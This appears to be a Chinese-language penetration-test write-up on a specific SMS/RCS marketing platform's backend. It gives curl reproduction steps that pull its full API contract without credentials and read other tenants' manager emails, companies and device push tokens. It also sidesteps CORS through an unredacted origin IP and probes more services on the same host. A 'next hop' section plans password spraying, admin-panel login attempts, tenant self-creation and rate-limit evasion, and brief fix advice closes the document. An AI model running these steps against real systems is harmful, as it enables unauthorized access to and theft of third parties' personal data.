# EzText RCS/SMS 后端 —— 匿名 API 契约 + 跨租户 PII 读取

## 结论

`api-smbserver.<domain>` 是 EzText（RCS/SMS 营销平台）的 nginx 前置 Spring Boot 后端
（Spring Boot 1.0，自述标题 `EzText API`，Tomcat，会话用 JSESSIONID，springdoc 3.1）。

springdoc 与只读业务接口被留在了鉴权白名单外，**无任何凭据**即成立：

| 端点 | 结果 | 价值 |
| --- | --- | --- |
| `GET /v3/api-docs` | 200 / ~179KB | 210 条路由 + 全部参数，完整攻击面自述 |
| `GET /swagger-ui/index.html` | 200 | 交互式调试面 |
| `GET /api/ping` | 200 | 后端存活确认 |
| `GET /api/voice-bots/all` | 200 / ~14116B | 多租户 bot、MANAGER 用户邮箱/公司/网站/状态、deviceId、**FCM pushToken** |
| `GET /api/webhook/chatbot/create` | 200 / 81B | 每请求签发真实 conversationId，可无限造 |
| SockJS `/webhook/chatbot/connect` | — | 配合上面 uuid 可建 STOMP 连接 |
| `GET /api/blogs`（负控） | **401 / 0B** | 证明并非全站裸奔 |

同机（`<source-ip>`）还有：

- `:8080` —— 就是 nginx 后面这台 Spring Boot 本身，绕过 443 的 nginx 同样可达；
- `:8081` / `:8082` —— 独立 FastAPI 服务 `VoiceCustomerCare`（Twilio webhook 面），
  `/docs`、`/redoc`、`/openapi.json`、`/healthz` 全匿名 200；`/businesses` 401 "invalid token"，
  但 **POST 空体返回 422 并把必填字段名列出来**，可反推契约；
- vhost `admin.texting.<domain>` —— 公开的管理后台 SPA（`<title>Direct-to-Customer Messaging Admin</title>`），
  主包 `baseURL` 硬编码 `https://api-smbserver.<domain>/api`，它的 token 就是解锁 `/api/products/*` 与
  `/api/uploads/image` 的钥匙。

## 前置

1. 无 Cookie / Authorization / 账号。
2. **必须带 `Origin: https://www.<domain>`** —— 该站 CORS 白名单只放官网域名，不带或换别家一律
   `403 Invalid CORS request`。若无法确定官网 Origin，改走源站 IP 直连（见下）并省略 Origin。
3. `curl --noproxy '*'`（本机 HTTP 代理会污染结论）、`-k`（源站证书 CN 不匹配）。

## 复现

```bash
T=https://api-smbserver.<domain>
O='Origin: https://www.<domain>'

# 0) 指纹
curl -sk --noproxy '*' -H "$O" -D - $T/api/ping | head -12
# → 200 + 空体/时间戳，响应头 Server: nginx、Set-Cookie: JSESSIONID

# 1) 全量契约
curl -sk --noproxy '*' -H "$O" $T/v3/api-docs -o docs.json -w '%{http_code} %{size_download}\n'
# → 200 179129
#    {"openapi":"3.1.0","info":{"title":"EzText API","version":"1.0"},... 210 paths ...}
grep -oE '"/api/[^"]+"' docs.json | sort -u | wc -l

# 2) 跨租户 PII
curl -sk --noproxy '*' -H "$O" $T/api/voice-bots/all -o voicebots.json -w '%{http_code} %{size_download}\n'
# → 200 14116
#    {"success":true,"data":{"totalElements":5,"contents":[
#      {"id":105,"botId":"+1748...","user":{"username":"<a@tenant1>","email":"<a@tenant1>",
#       "companyName":"...","type":"MANAGER"},"devices":[{"pushToken":"d71c...:APA91b..."}]}, ...]}}
python3 -c "import json;d=json.load(open('voicebots.json'))['data']['contents'];print(len(d))"

# 3) 匿名建会话
curl -sk --noproxy '*' -H "$O" $T/api/webhook/chatbot/create
# → 200 {"success":true,"data":{"conversationId":"f6f1bce0-...-..."}}   连打两次 uuid 不同

# 4) 负控（证明不是全站裸奔）
curl -sk --noproxy '*' -H "$O" -D - $T/api/blogs | head -5
# → 401、Content-Length: 0，无 WWW-Authenticate
# 需角色的家族：/api/products/* → 403 + Set-Cookie: JSESSIONID
# 写面：/api/register 恒 403、/api/uploads/image 401

# 5) 源站 IP 直连（不需要 Origin，避开 CORS）
S=3.19.216.152
curl -sk --noproxy '*' https://$S/api/voice-bots/all -w '\n%{http_code}\n' | tail -3
curl -sk --noproxy '*' --resolve admin.texting.<domain>:443:$S https://admin.texting.<domain>/ | head -5

# 6) 同机 FastAPI 文档面
for p in 8081 8082; do
  curl -s --noproxy '*' "http://$S:$p/docs"        -o /dev/null -w "$p /docs %{http_code}\n"
  curl -s --noproxy '*' "http://$S:$p/openapi.json" -o /dev/null -w "$p /openapi %{http_code}\n"
  curl -s --noproxy '*' -X POST -H 'Content-Type: application/json' -d '{}' \
       "http://$S:$p/businesses" -w "\n$p biz %{http_code}\n" | tail -4
done
# → /docs /openapi.json 200；/businesses 401 invalid token，但空体 POST → 422 列出必填字段
```

## 判据

| 观察 | 判定 |
| --- | --- |
| `/v3/api-docs` 200 且 `openapi` 字段可解析、paths 上百 | 全量契约泄露，默认拿 |
| `/api/voice-bots/all` 200 且 `contents[]` 非空、含 pushToken | 跨租户 PII 读取成立（不是空壳） |
| `chatbot/create` 连打两次 conversationId 不同 | 服务端真实签发，非回显 |
| 同机 `/api/blogs` 401 / 0B | 说明白名单是逐条缺配，按 docs.json 逐条比 200 与 401 |
| 8081 `/openapi.json` 200 | 第二个独立后端文档面同样失守 |

## 影响与下一跳

- 5 个租户的 MANAGER 邮箱/公司/网站 + 设备 deviceId/FCM pushToken → 可定向推送、可做账号喷洒的用户名池；
- 210 条路由契约 → 直接按 openapi 挑 upload / 写面 / 特权族复测；
- admin SPA 公开 + token 解锁 `/api/products/*`：先看 `static/js/main.<hash>.js` 的登录逻辑与 baseURL，
  再打 `/api/login`（401/429，存在全局限流，先量失败基线字节再小批量）；
- 8081 的 `/businesses` 可注册/登录 Twilio webhook 面，422 反推字段后尝试自建 tenant。

## 常见失败原因

- `403 Invalid CORS request`：漏带 `Origin: https://www.<domain>`，或带了别家 / 多带了一个域；
- `403 + Content-Length: 0 + JSESSIONID`：打到需角色的 `products`/`uploads` 家族，不是没洞；
- `502` / 卡住：没加 `--noproxy '*'`；证书报错：没加 `-k`；
- `429`：全局限流，退避 60s，别连续喷洒。

## 修复建议（写给开发）

springdoc 与 `/v3/api-docs`、`/swagger-ui/**` 在非内网必须显式纳入鉴权或至少按网段限制；
`/api/voice-bots/all` 收回后按租户过滤；`/webhook/chatbot/create` 加频率控制与一次性 nonce；
8081/8082 的 `/docs`、`/openapi.json` 在生产关掉或加 Basic。